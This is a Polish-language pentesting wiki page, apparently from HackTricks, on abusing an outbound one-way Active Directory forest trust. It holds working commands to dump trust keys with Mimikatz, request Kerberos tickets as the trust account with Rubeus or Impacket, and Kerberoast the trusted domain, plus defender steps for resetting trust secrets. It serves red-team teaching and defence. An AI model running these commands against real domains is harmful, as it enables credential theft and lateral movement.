# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Domena zewnętrznego lasu — jednokierunkowe (wychodzące)

{{#include ../../banners/hacktricks-training.md}}

W tym scenariuszu **Twoja domena** **ufa** niektórym **podmiotom zabezpieczeń** z **innej domeny/lasu**.

## <span class="translation-source-anchor" id="enumeration"></span>Rozpoznanie

### <span class="translation-source-anchor" id="outbound-trust"></span>Zaufanie wychodzące

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

Jeśli masz dostępny moduł AD, sprawdź również bezpośrednio **obiekt zaufanej domeny (TDO)** . Pozwoli to uzyskać surowe dane zaufania oparte na LDAP, których później będziesz potrzebować, aby zdecydować, czy łatwiejszą drogą jest **nadużycie FSP/grupy** , czy **nadużycie konta zaufania**:

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

Warto również sprawdzić, gdzie faktycznie przyznano dostęp obcym podmiotom zabezpieczeń z `CN=ForeignSecurityPrincipals`. Typowe okazje to:

- **Lokalny administrator** na serwerze/kontrolerze domeny w bieżącej domenie
- Członkostwo w **niestandardowej grupie domenowej** , która ma listy ACL dotyczące użytkowników/komputerów/obiektów GPO
- Uprawnienia do modyfikowania **obiektów komputerów**, co może później umożliwić [RBCD](resource-based-constrained-delegation.md), jeśli pozwala na to konfiguracja zaufania

## <span class="translation-source-anchor" id="trust-account-attack"></span>Atak na konto zaufania

Gdy między domeną/lasem **B** a domeną/lasem **A** zostaje ustanowione zaufanie jednokierunkowe (**B ufa A**), w domenie **A** tworzone jest **konto zaufania** dla domeny **B** . Z perspektywy zaufania wychodzącego w domenie **A** ma to znaczenie, ponieważ jeśli później uda Ci się przejąć domenę **B** (stronę ufającą), możesz zrzucić znajdujący się tam sekret zaufania i uwierzytelnić się z powrotem w domenie **A** jako `B$`.<sup>[[1]](#references)</sup>

Najważniejsze jest zrozumienie, że hasło i dane Kerberos dla tego konta zaufania można wyodrębnić z kontrolera domeny w domenie **ufającej** za pomocą:<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

Dzieje się tak, ponieważ konto zaufania utworzone w domenie **zaufanej** jest włączonym podmiotem, który otrzymuje podstawowe uprawnienia zwykłego użytkownika domeny. Często wystarcza to, by rozpocząć enumerację LDAP, zażądać biletów i znaleźć kolejną ścieżkę eskalacji uprawnień.<sup>[[1]](#references)</sup>

W scenariuszu, w którym `ext.local` jest domeną **ufającą** , a `root.local` domeną **zaufaną** , w domenie `root.local` tworzone jest konto użytkownika o nazwie `EXT$`. Zrzucenie kluczy zaufania z `ext.local` ujawnia poświadczenia, których można użyć jako `root.local\EXT$` w domenie `root.local`:<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

Następnie użyj wyodrębnionego klucza **RC4** , aby uwierzytelnić się jako `root.local\EXT$` w domenie `root.local`:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

Następnie przeprowadź enumerację zaufanej domeny jako ten podmiot, na przykład wykonując Kerberoasting SPN o wysokiej wartości w domenie `root.local`:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>W systemie Linux

Jeśli udało Ci się odzyskać klucz konta zaufania **RC4** , tę samą metodę można zastosować w systemie Linux za pomocą Impacket:

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

Jeśli **RC4** nie jest akceptowany, użyj odzyskanego **hasła w postaci jawnego tekstu** (lub wyprowadzonych kluczy **AES** ) i skorzystaj ze standardowych procedur [Over-Pass-the-Hash / Pass-the-Key](over-pass-the-hash-pass-the-key.md) oraz [Kerberoast](kerberoast.md), wykorzystując uzyskany dostęp.

### <span class="translation-source-anchor" id="key-material-gotchas"></span>Pułapki związane z materiałem kluczowym

Nie myl **kluczy zaufania** z **poświadczeniami konta zaufania**:<sup>[[1]](#references)</sup>

- W przypadku zaufania jednokierunkowego obie strony przechowują **TDO**, ale rzeczywiste konto użytkownika **`EXT$` istnieje tylko w domenie zaufanej**.
- Aktualne hasło konta zaufania jest odzwierciedlone w tajnym składniku zaufania TDO (`NewPassword` / bieżący klucz zaufania).
- Klucz zaufania **RC4** to najłatwiejszy do ponownego wykorzystania artefakt w `asktgt` w roli konta zaufania; w domyślnych konfiguracjach jest to zwykle działający typ szyfrowania, ponieważ konto zaufania często ma pustą wartość `msDS-SupportedEncryptionTypes`.
- Jeśli rozważasz użycie **kluczy zaufania AES**, pamiętaj, że nie można ich stosować zamiennie z kluczami AES konta zaufania, ponieważ różnią się wartościami soli.

Dlatego w przypadku techniki opisanej na tej stronie wybierz zrzut **materiału RC4** albo odzyskane hasło w postaci **jawnej** .<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>Pozyskiwanie jawnego hasła zaufania

W poprzednim scenariuszu użyto skrótu zaufania zamiast **jawnego hasła** (które również jest **zrzucane przez mimikatz**).<sup>[[1]](#references)</sup>

Jawne hasło można uzyskać, konwertując dane wyjściowe \[ CLEAR ] programu mimikatz z zapisu szesnastkowego i usuwając bajty zerowe `\x00`:<sup>[[1]](#references)</sup>

![Atak na konto zaufania — pozyskiwanie jawnego hasła zaufania: jawne hasło można uzyskać, konwertując dane wyjściowe ( CLEAR ) programu mimikatz z zapisu szesnastkowego i usuwając bajty zerowe...](<../../images/image (938).png>)

Podczas tworzenia relacji zaufania użytkownik musi czasem wpisać hasło zaufania. W tej demonstracji klucz jest pierwotnym hasłem zaufania, czytelnym dla człowieka. Gdy klucz jest rotowany (domyślnie co 30 dni), jawny tekst zwykle przestaje być czytelny dla człowieka, ale nadal można go technicznie używać.<sup>[[1]](#references)</sup>

Jawnego hasła można użyć do standardowego uwierzytelniania jako konto zaufania, zamiast żądać biletu TGT z użyciem klucza tajnego Kerberos tego konta. Tutaj przeszukujemy `root.local` z poziomu `ext.local` w poszukiwaniu członków grupy `Domain Admins`:<sup>[[1]](#references)</sup>

![Atak na konto zaufania — pozyskiwanie jawnego hasła zaufania: jawnego hasła można użyć do standardowego uwierzytelniania jako konto zaufania, zamiast żądać biletu TGT...](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>Ograniczenia praktyczne

> [!WARNING]
> Konta zaufania to kłopotliwe podmioty. Logowanie interaktywne, takie jak **RUNAS / konsola / RDP** , nie jest w tym przypadku typowym rozwiązaniem, a próby uwierzytelniania **NTLM** mogą kończyć się błędem `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT`. Zamiast tego planuj **logowanie sieciowe Kerberos** (`asktgt`, LDAP, CIFS, Kerberoast).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>Informacja o utrzymaniu dostępu i usuwaniu śladów

Jeśli obrońcy zorientują się, że domena ufająca została przejęta, powinni zmienić tajny składnik zaufania **po obu stronach** za pomocą polecenia `netdom trust ... /resetOneSide ...`. Z perspektywy operatora ma to znaczenie, ponieważ **ręczne resetowanie natychmiast unieważnia poprzedni materiał zaufania**, podczas gdy przy standardowej rotacji hasła zaufania bieżąca i poprzednia wartość pozostają dostępne przez okres przejściowy.<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Filtr SID jako granica bezpieczeństwa między domenami? (część 7) — atak na konto zaufania — z domeny ufającej do zaufanej](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [Odzyskiwanie lasu AD — resetowanie hasła zaufania](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
